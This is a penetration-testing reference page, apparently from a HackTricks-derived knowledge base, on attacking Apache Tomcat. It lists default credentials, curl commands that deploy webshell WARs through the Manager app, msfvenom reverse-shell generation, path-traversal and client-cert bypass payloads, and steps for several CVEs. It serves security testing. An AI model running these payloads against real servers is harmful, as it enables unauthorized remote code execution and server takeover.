# Apache Tomcat

`network-services-pentesting/pentesting-web/tomcat/README.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/tomcat/README.md)

> Apache Tomcat servlet container whose Manager app (WAR deploy) yields RCE on weak/default creds, plus a family of path-traversal, writable-DefaultServlet PUT, deserialization and client-cert bypass flaws.

## Fire when you see (fingerprints)
- HTTP on port 8080 (default) or AJP connector on 8009
- /docs/ index page whose title tag reveals the Tomcat version
- Presence of /manager/html, /manager/status, /manager/text, /host-manager
- Default error pages ("HTTP Status 404 – Not Found / Apache Tomcat")
- Basic-auth prompt on /manager/html realm
- JSESSIONID cookie; .jsp / servlet URLs; /examples/ sample apps


## Detection
- curl -s http://host:8080/docs/ | grep Tomcat for version
- Probe /manager/html, /manager/status, /host-manager for existence and auth prompt
- Test default creds admin:admin, tomcat:tomcat, admin:s3cr3t, tomcat:s3cr3t, admin:tomcat, admin:
- Enumerate /examples/* sample scripts (numguess.jsp, snoop.jsp, SessionExample) for info-leak/XSS
- Writable DefaultServlet probe: curl -X PUT --data test http://host:8080/ht_test.txt then GET it back
- Path-traversal probe: /lalala/..;/manager/html and /;param=value/manager/html


## Exploitation
- Manager WAR deploy -> RCE: curl --upload-file shell.war -u tomcat:pass 'http://host:8080/manager/text/deploy?path=/shell'
- msfvenom -p java/jsp_shell_reverse_tcp -f war -o revshell.war then deploy and hit /revshell/
- Manual JSP webshell packed into WAR (jar -cvf webshell.war *) and request /backup/cmd.jsp
- CVE-2017-12615/12617: PUT /x.jsp/ (trailing slash) writes executable x.jsp when DefaultServlet readonly=false
- CVE-2025-24813: partial PUT with Content-Range stages serialized gadget as .<name>.session, then Cookie: JSESSIONID=.<name> triggers deserialization (needs gadget lib on classpath)
- CVE-2007-1860 mod_jk double-encoded traversal: pathTomcat/%252E%252E/manager/html


## Escalation
- Manager access -> WAR deploy -> OS command execution (webshell / reverse shell)
- Path traversal -> reach protected Manager -> creds/deploy -> RCE
- Writable DefaultServlet -> JSP upload -> RCE
- Loot tomcat-users.xml for realm creds/roles -> Manager -> RCE; in-memory servlet-filter shells for persistence


## Bypasses
- Reverse-proxy mapping traversal: /..;/manager/html and matrix-param /;param=value/manager/html to reach protected paths
- Double URL encoding %252E%252E (mod_jk < 1.2.23)
- Client-cert auth bypass: TLS SNI = unprotected vhost + HTTP Host = protected vhost on same connector (curl --resolve public:443:IP -H 'Host: protected')


## Payloads
```
curl --upload-file monshell.war -u 'tomcat:password' "http://localhost:8080/manager/text/deploy?path=/monshell"
curl -X PUT --data 'test' http://target:8080/ht_test.txt
www.vulnerable.com/lalala/..;/manager/html
pathTomcat/%252E%252E/manager/html
curl -k --http1.1 --resolve public.example:443:192.0.2.10 -H 'Host: protected.example' https://public.example/protected-resource
```


## Tools
- msfvenom
- metasploit exploit/multi/http/tomcat_mgr_upload
- auxiliary/scanner/http/tomcat_mgr_login
- auxiliary/scanner/http/tomcat_enum
- hydra (http-get /manager/html)
- tomcatWarDeployer.py
- clusterd.py
- ApacheTomcatScanner


## Notes
- WAR deploy requires manager-gui (HTML) or manager-script (text API) role; manager-status is read-only; admin-gui/admin-script belong to Host Manager
- DefaultServlet readonly defaults true (PUT/DELETE rejected); allowPartialPut defaults true
- CVE-2025-24813 fixed in 9.0.99/10.1.35/11.0.3; a 5xx after the PUT is NOT proof of gadget execution
- find / -name tomcat-users.xml to locate realm file (path varies per install)


## Diagrams to review (not in text)
- `../../../images/image (150).png` — Screenshot of a typical default Tomcat error page used to fingerprint the server; look at the page title/footer branding and version string shown
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (150).png


## Related
- 8009-pentesting-apache-jserv-protocol-ajp (AJP request-attribute abuse / Ghostcat)
- put-method-webdav.md
- java-servlet-filter-memory-shells.md
- JSP getContextPath() resource-URL XSS


## Added from 3bdo-fathi archive (2026-12-15)

> Paraphrased study notes from https://3bdo-fathi.github.io (summaries of Bug Bounty Bootcamp, OWASP WSTG, HTB Academy, eCPPT and others). Leads for hypotheses, never evidence. Full source notes: skill `bb-hunt-methodology` → `references/`; mirror: `knowledge/3bdo-fathi/`.

*htb-academy-part-11-attacking-common-applications*
- CVE-2019-0232 (Windows, CGI servlet w/ enableCmdLineArguments, <=9.0.17): fuzz /cgi/FUZZ.bat and .cmd; a hit lets `?&dir` inject OS args.
- If PATH is stripped (`set` output lacks it) call binaries by full path, URL-encoding `:` and `\` (%3A %5C), e.g. `?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe`.
- Version often disclosed unauth at /docs/; Manager roles to check in tomcat-users: admin-gui, admin-script.
- msf windows/http/tomcat_cgi_cmdlineargs needs TARGETURI set to the discovered .bat path and ForceExploit true; treat as exploit-ref, validate with benign output only.
- Observable: unauth 401 body of /manager/html -> curl | grep role -> example tomcat-users config lists role names (admin-gui, admin-script); tells which roles to expect before any credential test
